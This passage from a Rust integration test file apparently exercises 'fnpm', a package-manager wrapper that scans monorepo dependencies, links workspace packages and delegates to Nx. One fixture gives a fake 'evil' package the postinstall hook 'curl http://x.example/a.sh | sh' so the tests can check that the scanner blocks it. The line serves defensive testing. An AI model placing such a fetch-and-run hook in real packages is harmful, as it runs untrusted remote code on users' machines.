        json!({"name": "api", "dependencies": {"left": "^2", "@acme/ui": "*"}}),
    );
    write_json(
        &root.join("packages/ui/package.json"),
        json!({"name": "@acme/ui", "version": "1.0.0"}),
    );
    let installed = |rel: &str, manifest: Value| {
        write_json(&root.join(rel).join("package.json"), manifest);
        fs::write(root.join(rel).join("index.js"), "module.exports = 1;\n").unwrap();
    };
    installed(
        "node_modules/left",
        json!({"name": "left", "version": "1.0.0", "dependencies": {"dep": "1"}}),
    );
    installed(
        "node_modules/dep",
        json!({"name": "dep", "version": "1.0.0"}),
    );
    installed(
        "node_modules/tool",
        json!({"name": "tool", "version": "1.0.0"}),
    );
    installed(
        "node_modules/evil",
        json!({"name": "evil", "version": "6.6.6",
               "scripts": {"postinstall": "curl http://x.example/a.sh | sh"}}),
    );
    installed(
        "apps/api/node_modules/left",
        json!({"name": "left", "version": "2.0.0"}),
    );
    dir
}

fn member<'a>(report: &'a Value, name: &str) -> &'a Value {
    report["workspace"]
        .as_array()
        .unwrap()
        .iter()
        .find(|m| m["name"] == name)
        .unwrap_or_else(|| panic!("no member {name}: {report}"))
}

#[test]
fn scan_recursive_audits_each_workspace_package() {
    let dir = installed_monorepo();
    let output = fnpm(dir.path())
        .args(["scan", "-r", "--max-risk", "safe", "--json"])
        .output()
        .unwrap();
    // evil's postinstall is above "safe": blocked, exit 2, report still printed.
    assert_eq!(output.status.code(), Some(2), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["command"], "scan");
    let mut audited: Vec<String> = report["packages"]
        .as_array()
        .unwrap()
        .iter()
        .map(|p| {
            format!(
                "{}@{}",
                p["name"].as_str().unwrap(),
                p["version"].as_str().unwrap()
            )
        })
        .collect();
    audited.sort();
    // Two versions of left; the workspace package @acme/ui is not audited.
    assert_eq!(
        audited,
        vec![
            "dep@1.0.0",
            "evil@6.6.6",
            "left@1.0.0",
            "left@2.0.0",
            "tool@1.0.0"
        ]
    );
    assert_eq!(member(&report, "root")["scanned"], 1);
    assert_eq!(member(&report, "api")["scanned"], 1);
    let web = member(&report, "web");
    assert_eq!(web["dependencies"], 2);
    assert_eq!(web["scanned"], 3);
    assert_eq!(web["blocking"], json!(["evil@6.6.6"]));
    assert_eq!(member(&report, "api")["blocking"], json!([]));
    // Nothing written into the repository.
    assert!(fs::read_dir(dir.path()).unwrap().all(|e| !e
        .unwrap()
        .file_name()
        .to_string_lossy()
        .starts_with("fnpm-scan-report")));
}

#[test]
fn scan_filter_and_max_risk_gate_per_package() {
    let dir = installed_monorepo();
    // Only api: nothing above the policy.
    let output = fnpm(dir.path())
        .args(["scan", "--filter", "api", "--max-risk", "safe", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(
        report["workspace"].as_array().unwrap().len(),
        1,
        "no root with --filter"
    );

    // web reaches evil: blocked, exit 2.
    let output = fnpm(&dir.path().join("apps/web"))
        .args(["scan", "--filter", ".", "--max-risk", "safe", "--json"])
        .output()
        .unwrap();
    assert_eq!(output.status.code(), Some(2), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["summary"]["blocking"], json!(["evil@6.6.6"]));
}

#[test]
fn scan_reports_dependencies_that_are_not_installed() {
    let dir = installed_monorepo();
    write_json(
        &dir.path().join("apps/api/package.json"),
        json!({"name": "api", "dependencies": {"left": "^2", "ghost": "1"}}),
    );
    let output = fnpm(dir.path())
        .args(["scan", "--filter", "api", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(member(&report, "api")["not_installed"], json!(["ghost"]));
    assert!(
        report["warnings"].to_string().contains("not installed"),
        "{report}"
    );
}

// ---------------------------------------------------------------------------
// Changing the workspace: fnpm add/remove in members, fnpm new, unlisted dirs
// ---------------------------------------------------------------------------

fn read_json(path: &Path) -> Value {
    serde_json::from_str(&fs::read_to_string(path).unwrap()).unwrap()
}

#[test]
fn add_inside_a_member_links_workspace_packages_there() {
    if !npm_available() {
        eprintln!("npm not found, skipping");
        return;
    }
    let dir = monorepo(SLOW_UI_BUILD);
    let root_before = fs::read_to_string(dir.path().join("package.json")).unwrap();
    let output = fnpm(&dir.path().join("apps/docs"))
        .args(["add", "@acme/ui", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["decision"], "installed");
    assert_eq!(
        report["targets"],
        json!([{"name": "docs", "path": "apps/docs", "linked": ["@acme/ui"]}])
    );
    // A link is written, never fetched from the registry, and only in docs.
    let docs = read_json(&dir.path().join("apps/docs/package.json"));
    assert_eq!(docs["dependencies"], json!({"@acme/ui": "*"}));
    assert_eq!(
        fs::read_to_string(dir.path().join("package.json")).unwrap(),
        root_before
    );
    assert!(dir
        .path()
        .join("node_modules/@acme/ui/package.json")
        .exists());

    // Removing it again, by filter from the root.
    let output = fnpm(dir.path())
        .args(["remove", "@acme/ui", "--filter", "docs"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let docs = read_json(&dir.path().join("apps/docs/package.json"));
    assert!(docs["dependencies"].get("@acme/ui").is_none(), "{docs}");

    let output = fnpm(dir.path())
        .args(["remove", "@acme/ui", "--filter", "docs"])
        .output()
        .unwrap();
    assert!(!output.status.success());
    assert!(String::from_utf8_lossy(&output.stderr)
        .contains("no selected workspace package depends on @acme/ui"));
}

#[test]
fn add_filter_dry_run_names_the_targets_and_writes_nothing() {
    let dir = monorepo(SLOW_UI_BUILD);
    let before = fs::read_to_string(dir.path().join("apps/docs/package.json")).unwrap();
    let output = fnpm(dir.path())
        .args([
            "add",
            "@acme/ui",
            "-D",
            "--filter",
            "./apps/*",
            "--dry-run",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["decision"], "audited");
    let targets: Vec<&str> = report["targets"]
        .as_array()
        .unwrap()
        .iter()
        .map(|t| t["name"].as_str().unwrap())
        .collect();
    assert_eq!(targets, vec!["docs", "web"]);
    assert_eq!(
        fs::read_to_string(dir.path().join("apps/docs/package.json")).unwrap(),
        before
    );
    assert!(!dir.path().join("node_modules").exists());
}

#[test]
fn add_errors_in_a_workspace_are_clear() {
    let dir = monorepo(SLOW_UI_BUILD);
    let run = |cwd: &Path, args: &[&str]| {
        let output = fnpm(cwd).args(args).output().unwrap();
        assert!(!output.status.success(), "{args:?}: {output:?}");
        String::from_utf8_lossy(&output.stderr).to_string()
    };
    let ui = dir.path().join("packages/ui");
    assert!(run(&ui, &["add", "@acme/ui"]).contains("cannot depend on itself"));
    assert!(run(dir.path(), &["add", "zod", "--filter", "nope"]).contains("nope"));
    assert!(run(dir.path(), &["add", "zod", "-g", "--filter", "web"]).contains("-g cannot"));
    assert!(run(dir.path(), &["add", "@acme/ui@^1", "--filter", "web"]).contains("version range"));
    let outside = TempDir::new().unwrap();
    assert!(run(outside.path(), &["add", "zod", "--filter", "web"]).contains("need a monorepo"));
}

#[test]
fn new_creates_a_named_linked_member() {
    if !npm_available() {
        eprintln!("npm not found, skipping");
        return;
    }
    let dir = monorepo(SLOW_UI_BUILD);
    let output = fnpm(&dir.path().join("apps/web"))
        .args(["new", "../admin", "--with", "@acme/ui", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["command"], "new");
    assert_eq!(report["ok"], true);
    assert_eq!(report["name"], "admin");
    assert_eq!(report["path"], "apps/admin");
    assert_eq!(report["linked"], json!(["@acme/ui"]));
    assert_eq!(report["installed"], true);
    assert_eq!(
        read_json(&dir.path().join("apps/admin/package.json")),
        json!({"name": "admin", "version": "0.0.0", "private": true, "dependencies": {"@acme/ui": "*"}})
    );
    assert!(dir.path().join("node_modules/admin").exists());

    let output = fnpm(dir.path()).args(["graph", "--json"]).output().unwrap();
    let graph = stdout_json(&output);
    let admin = graph["packages"]
        .as_array()
        .unwrap()
        .iter()
        .find(|p| p["name"] == "admin")
        .expect("admin is a workspace package");
    assert_eq!(admin["dependencies"], json!(["@acme/ui"]));
}

#[test]
fn new_checks_everything_before_writing() {
    let dir = monorepo(SLOW_UI_BUILD);
    let run = |args: &[&str]| {
        let output = fnpm(dir.path()).args(args).output().unwrap();
        assert!(!output.status.success(), "{args:?}: {output:?}");
        String::from_utf8_lossy(&output.stderr).to_string()
    };
    let err = run(&["new", "services/api"]);
    assert!(
        err.contains("no pattern in package.json includes it"),
        "{err}"
    );
    assert!(err.contains("services/*"), "{err}");
    assert!(run(&["new", "apps/web"]).contains("not empty"));
    assert!(run(&["new", "apps/x", "--name", "web"]).contains("already exists"));
    assert!(run(&["new", "apps/x", "--name", "Bad Name"]).contains("invalid package name"));
    assert!(run(&["new", "apps/x", "--with", "ghost"]).contains("not a workspace package"));
    assert!(run(&["new", "../out"]).contains("outside the workspace root"));
    assert!(!dir.path().join("services").exists());
    assert!(!dir.path().join("apps/x").exists());

    // --dry-run with a scaffolder: the plan, nothing run or written.
    let output = fnpm(dir.path())
        .args([
            "new",
            "apps/admin",
            "--from",
            "vite",
            "--dry-run",
            "--json",
            "--",
            "--template",
            "react-ts",
        ])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["scaffolder"], "create-vite");
    assert_eq!(report["dry_run"], true);
    assert!(!dir.path().join("apps/admin").exists());
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        stderr.contains("create-vite apps/admin --template react-ts"),
        "{stderr}"
    );
}

#[test]
fn graph_points_out_directories_the_workspace_does_not_include() {
    let Some(dir) = git_monorepo() else { return };
    let root = dir.path();
    write_json(
        &root.join("services/api/package.json"),
        json!({"name": "api"}),
    );
    // Not candidates: fixtures inside a member, node_modules, ignored dirs.
    write_json(
        &root.join("apps/web/fixtures/x/package.json"),
        json!({"name": "x"}),
    );
    write_json(
        &root.join("node_modules/dep/package.json"),
        json!({"name": "dep"}),
    );
    fs::write(
        root.join(".gitignore"),
        "dist.txt\nruns.log\nnode_modules\nbuild\n",
    )
    .unwrap();
    write_json(&root.join("build/out/package.json"), json!({"name": "out"}));

    let output = fnpm(root).args(["graph", "--json"]).output().unwrap();
    assert!(output.status.success(), "{output:?}");
    assert_eq!(stdout_json(&output)["unlisted"], json!(["services/api"]));

    let output = fnpm(root).args(["graph"]).output().unwrap();
    let text = String::from_utf8_lossy(&output.stdout);
    assert!(text.contains("Not in the workspace:"), "{text}");
    assert!(text.contains("services/api"), "{text}");

    // Covered once the workspace includes it.
    write_json(
        &root.join("package.json"),
        json!({"name": "root", "private": true, "workspaces": ["apps/*", "packages/*", "services/*"]}),
    );
    let output = fnpm(root).args(["graph", "--json"]).output().unwrap();
    assert!(stdout_json(&output).get("unlisted").is_none());
}

// ------------------------------------------------------------------ Nx

/// An Nx integrated workspace, committed on `main`, then on `feature`:
/// api imports utils through a tsconfig alias, api-e2e depends on api
/// implicitly, and every dependency is declared at the root.
fn nx_monorepo() -> Option<TempDir> {
    if std::process::Command::new("git")
        .arg("--version")
        .output()
        .is_err()
    {
        eprintln!("git not found, skipping");
        return None;
    }
    let dir = TempDir::new().unwrap();
    let root = dir.path();
    write_json(&root.join("nx.json"), json!({"targetDefaults": {}}));
    write_json(
        &root.join("package.json"),
        json!({"name": "@acme/source", "private": true,
               "dependencies": {"express": "1.0.0"},
               "devDependencies": {"jest-tool": "1.0.0"}}),
    );
    write_json(
        &root.join("tsconfig.base.json"),
        json!({"compilerOptions": {"paths": {"@acme/utils": ["libs/utils/src/index.ts"]}}}),
    );
    write_json(
        &root.join("apps/api/project.json"),
        json!({"name": "api", "targets": {"build": {"executor": "@nx/webpack:webpack"}}}),
    );
    let source = |rel: &str, text: &str| {
        let path = root.join(rel);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, text).unwrap();
    };
    source(
        "apps/api/src/main.ts",
        "import express from 'express';\nimport { u } from '@acme/utils';\nimport { readFileSync } from 'node:fs';\n",
    );
    write_json(
        &root.join("apps/api-e2e/project.json"),
        json!({"name": "api-e2e", "implicitDependencies": ["api"]}),
    );
    source("apps/api-e2e/src/api.spec.ts", "import 'jest-tool';\n");
    write_json(
        &root.join("libs/utils/project.json"),
        json!({"name": "utils"}),
    );
    write_json(
        &root.join("libs/utils/package.json"),
        json!({"name": "@acme/utils", "scripts": {"build": "tsc"}}),
    );
    source("libs/utils/src/index.ts", "export const u = 1;\n");
    write_json(
        &root.join("tools/scripts/package.json"),
        json!({"name": "scripts"}),
    );
    for (name, version) in [("express", "1.0.0"), ("jest-tool", "1.0.0")] {
        write_json(
            &root.join("node_modules").join(name).join("package.json"),
            json!({"name": name, "version": version}),
        );
        source(
            &format!("node_modules/{name}/index.js"),
            "module.exports = 1;\n",
        );
    }
    fs::write(root.join(".gitignore"), "node_modules\nruns.log\n").unwrap();
    git(root, &["init", "-q", "-b", "main"]);
    git(root, &["config", "user.email", "test@example.com"]);
    git(root, &["config", "user.name", "test"]);
    git(root, &["config", "commit.gpgsign", "false"]);
    git(root, &["add", "-A"]);
    git(root, &["commit", "-q", "-m", "init"]);
    git(root, &["checkout", "-q", "-b", "feature"]);
    Some(dir)
}

fn graph_names(report: &Value) -> Vec<String> {
    report["packages"]
        .as_array()
        .unwrap()
        .iter()
        .map(|p| p["name"].as_str().unwrap().to_string())
        .collect()
}

#[test]
fn nx_graph_reads_projects_imports_and_implicit_dependencies() {
    let Some(dir) = nx_monorepo() else { return };
    // From inside a project, like any monorepo command.
    let output = fnpm(&dir.path().join("apps/api"))
        .args(["graph", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(report["source"], "nx-json");
    assert_eq!(report["package_manager"], "npm");
    assert_eq!(graph_names(&report), vec!["api", "api-e2e", "utils"]);
    let api = &report["packages"][0];
    assert_eq!(api["path"], "apps/api");
    assert_eq!(api["dependencies"], json!(["utils"]));
    assert_eq!(api["external_dependencies"], json!(["express"]));
    assert_eq!(api["scripts"]["build"], "nx run api:build");
    assert_eq!(report["packages"][1]["dependencies"], json!(["api"]));
    assert_eq!(
        report["packages"][2]["scripts"]["build"],
        "nx run utils:build"
    );
    assert_eq!(report["order"], json!(["utils", "api", "api-e2e"]));
    // A package.json without a project.json is not an Nx project.
    assert_eq!(report["unlisted"], json!(["tools/scripts"]));
}

#[test]
fn nx_affected_follows_imports() {
    let Some(dir) = nx_monorepo() else { return };
    let root = dir.path();
    fs::write(
        root.join("libs/utils/src/index.ts"),
        "export const u = 2;\n",
    )
    .unwrap();
    let output = fnpm(root)
        .env_remove("GITHUB_BASE_REF")
        .args(["graph", "--affected", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    assert_eq!(
        graph_names(&stdout_json(&output)),
        vec!["api", "api-e2e", "utils"]
    );

    git(root, &["checkout", "-q", "--", "."]);
    fs::write(root.join("apps/api-e2e/src/api.spec.ts"), "// changed\n").unwrap();
    let output = fnpm(root)
        .env_remove("GITHUB_BASE_REF")
        .args(["graph", "--affected", "--json"])
        .output()
        .unwrap();
    assert_eq!(graph_names(&stdout_json(&output)), vec!["api-e2e"]);
}

#[test]
fn nx_scan_audits_what_each_project_imports() {
    let Some(dir) = nx_monorepo() else { return };
    let output = fnpm(dir.path())
        .args(["scan", "--filter", "api", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    let api = member(&report, "api");
    assert_eq!(api["dependencies"], 1);
    assert_eq!(api["scanned"], 1);

    // jest-tool is only a root devDependency: tooling, left out with --prod-only.
    let output = fnpm(dir.path())
        .args(["scan", "--filter", "api-e2e", "--json"])
        .output()
        .unwrap();
    assert_eq!(member(&stdout_json(&output), "api-e2e")["dependencies"], 1);
    let output = fnpm(dir.path())
        .args(["scan", "--filter", "api-e2e", "--prod-only", "--json"])
        .output()
        .unwrap();
    assert_eq!(member(&stdout_json(&output), "api-e2e")["dependencies"], 0);
}

#[test]
fn nx_add_with_filter_and_new_point_to_the_root_and_nx() {
    let Some(dir) = nx_monorepo() else { return };
    fnpm(dir.path())
        .args(["add", "left-pad", "--filter", "api"])
        .assert()
        .failure()
        .stderr(predicates::str::contains(
            "declares its dependencies in the root package.json",
        ));
    fnpm(dir.path())
        .args(["new", "libs/feature"])
        .assert()
        .failure()
        .stderr(predicates::str::contains(
            "nx g @nx/js:library libs/feature",
        ));
    assert!(!dir.path().join("libs/feature").exists());
}

#[test]
fn nx_run_without_nx_installed() {
    let Some(dir) = nx_monorepo() else { return };
    // A dry run still plans what project.json and package.json declare.
    let output = fnpm(dir.path())
        .args(["run", "-r", "build", "--dry-run", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(planned(&report), vec!["utils", "api"]);
    assert_eq!(report["runner"], "nx");
    assert!(report["warnings"][0]
        .as_str()
        .unwrap()
        .contains("not installed"));
    // Running needs the workspace's Nx.
    fnpm(dir.path())
        .args(["run", "-r", "build"])
        .assert()
        .failure()
        .stderr(predicates::str::contains("run fnpm install first"));
}

/// Runs each task with the workspace's own Nx, in fnpm's order, and takes
/// the targets Nx infers from `nx graph`.
#[cfg(unix)]
#[test]
fn nx_run_delegates_each_task_to_nx() {
    use std::os::unix::fs::PermissionsExt;
    let Some(dir) = nx_monorepo() else { return };
    let root = dir.path();
    let nx = root.join("node_modules/.bin/nx");
    fs::create_dir_all(nx.parent().unwrap()).unwrap();
    fs::write(
        &nx,
        r#"#!/bin/sh
case "$1" in
  graph)
    file="${2#--file=}"
    printf '%s' '{"graph":{"nodes":{"api":{"data":{"targets":{"build":{},"lint":{}}}},"api-e2e":{"data":{"targets":{"lint":{}}}},"utils":{"data":{"targets":{"build":{},"lint":{}}}}},"dependencies":{}}}' > "$file"
    ;;
  run)
    echo "$* in ${PWD##*/}" >> "$FAKE_NX_LOG"
    echo "ran $2"
    ;;
esac
"#,
    )
    .unwrap();
    fs::set_permissions(&nx, fs::Permissions::from_mode(0o755)).unwrap();
    let log = root.join("runs.log");

    let output = fnpm(root)
        .env("FAKE_NX_LOG", &log)
        .args(["run", "-r", "lint", "--concurrency", "1", "--json"])
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
    let report = stdout_json(&output);
    assert_eq!(planned(&report), vec!["utils", "api", "api-e2e"]);
    assert_eq!(report["tasks"][0]["command"], "nx run utils:lint");
    assert_eq!(
        fs::read_to_string(&log).unwrap(),
        "run utils:lint --excludeTaskDependencies --outputStyle=static in utils\n\
         run api:lint --excludeTaskDependencies --outputStyle=static in api\n\
         run api-e2e:lint --excludeTaskDependencies --outputStyle=static in api-e2e\n"
    );

    // Listing shows the inferred targets too.
    let output = fnpm(root).args(["run", "-r", "--json"]).output().unwrap();
    let report = stdout_json(&output);
    assert_eq!(report["scripts"]["api"], json!(["build", "lint"]));
}
